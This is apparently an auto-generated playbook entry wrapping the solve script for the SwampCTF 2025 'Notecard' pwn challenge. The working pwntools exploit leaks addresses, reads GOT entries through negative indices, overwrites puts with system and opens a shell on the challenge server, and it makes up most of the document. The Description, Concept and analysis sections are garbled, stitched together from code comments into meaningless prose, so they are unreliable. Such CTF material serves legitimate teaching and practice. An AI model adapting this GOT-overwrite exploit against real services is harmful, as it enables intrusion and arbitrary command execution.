# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7670E6CC599B339E`
> Repository: ufsit/SwampCTF-2025-Challenges
> Original path: pwn/Notecard/solve/solve.py
> Source: https://github.com/ufsit/SwampCTF-2025-Challenges/blob/c279baf433ddc9ebf417d5e086603aceba5b19b7/pwn/Notecard/solve/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** SwampCTF 2025 Challenges
**Difficulty:** 

## Description

Load the binary Start the process p = process("./og") p = gdb.debug("./a.out", "break main\nrun") Get addresses from binary and calculate it's offsets start_addr = binary.symbols['exit_internal'] Compute offsets Send the payload

## Concept

Load the binary Start the process p = process("./og") p = gdb.debug("./a.out", "break main\nrun") Get addresses from binary and calculate it's offsets start_addr = binary.symbols['exit_internal'] Compute offsets Send the payload

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- binary_exploitation

## Tools

pwntools, gdb

## Phases

### analysis: Review the documented script

Load the binary Start the process p = process("./og") p = gdb.debug("./a.out", "break main\nrun") Get addresses from binary and calculate it's offsets start_addr = binary.symbols['exit_internal'] Compute offsets Send the payload

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
from pwn import *

# Load the binary
binary = ELF("./notecard")
libc = ELF("./libc.so.6")

# Start the process
#p = process("./og")
p = remote("chals.swampctf.com", 40002)
#p = gdb.debug("./a.out", "break main\nrun")

context.log_level='info'

# Get addresses from binary and calculate it's offsets
#start_addr = binary.symbols['exit_internal']
start_addr = 0x1270
puts_got = binary.got['puts']
printf_got = binary.got['printf']

# Compute offsets
offset_puts = puts_got - start_addr
offset_printf = printf_got - start_addr

payload = b"A" * 24

# Send the payload
p.sendline(payload)

test = p.recvuntil(b"Change it?")
log.info(f"String: {test[:-11]}")

p.sendline(b"n")

ptr = p.recvuntil(b"!")
log.info(f"Full Leak: {ptr}")
log.info(f"Leak ptr len: {len(ptr[38:-1])}")
leak = u64(flat(ptr[38:-1],p16(0)))
log.info(f"Leak: {hex(leak)}")

log.info(f"Found start_addr: {hex(start_addr)}")
log.info(f"Found puts_got: {hex(puts_got)}")
log.info(f"Found printf_got: {hex(printf_got)}")

log.info(f"Calculated puts got: {hex(leak + offset_puts)}")
log.info(f"Calculated printf got: {hex(leak + offset_printf)}")

#Send calculated leaks
p.sendlineafter(b">",b"2")
p.sendlineafter(b":",b"4")
p.sendline(flat(b"A"*24,p64(leak + offset_printf), p64(leak + offset_puts)))

#Read the value of puts
p.sendlineafter(b">",b"1")
p.sendlineafter(b":",b"-2")
puts_leak = p.recvuntil(b"0 -")[1:-4]
puts_address = u64(flat(puts_leak, p16(0)))
log.info(f"puts addr: {hex(puts_address)}")

#Read the value of printf
p.sendlineafter(b">",b"1")
p.sendlineafter(b":",b"-3")
printf_leak = p.recvuntil(b"0 -")[1:-4]
log.info(f"printf leak: {printf_leak}")
printf_address = u64(flat(printf_leak, p16(0)))
log.info(f"printf addr: {hex(printf_address)}")

libc_puts = libc.symbols["puts"]
libc_printf = libc.symbols["printf"]

offset = puts_address - libc_puts
system_address = offset + libc.symbols["system"]

log.info(f"system addr: {hex(system_address)}")

#write /bin/sh somewhere

p.sendlineafter(b">",b"2")
p.sendlineafter(b":",b"1")
#p.sendline(flat(b"/bin/sh", p8(0) * (40 - len(b"/bin/sh"))))
p.sendline(b"/bin/sh")

# overwrite puts got
p.sendlineafter(b">",b"2")
p.sendlineafter(b":",b"-2")
#p.sendline(flat(p64(system_address), p8(0) * (40 - len(p64(system_address)))))
p.sendline(p64(system_address))

p.sendlineafter(b">",b"1")
p.sendlineafter(b":",b"1")

p.interactive()

# Interact with the shell if needed
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `ufsit/SwampCTF-2025-Challenges`
- Path: `pwn/Notecard/solve/solve.py`
- Commit: `c279baf433ddc9ebf417d5e086603aceba5b19b7`
- URL: https://github.com/ufsit/SwampCTF-2025-Challenges/blob/c279baf433ddc9ebf417d5e086603aceba5b19b7/pwn/Notecard/solve/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
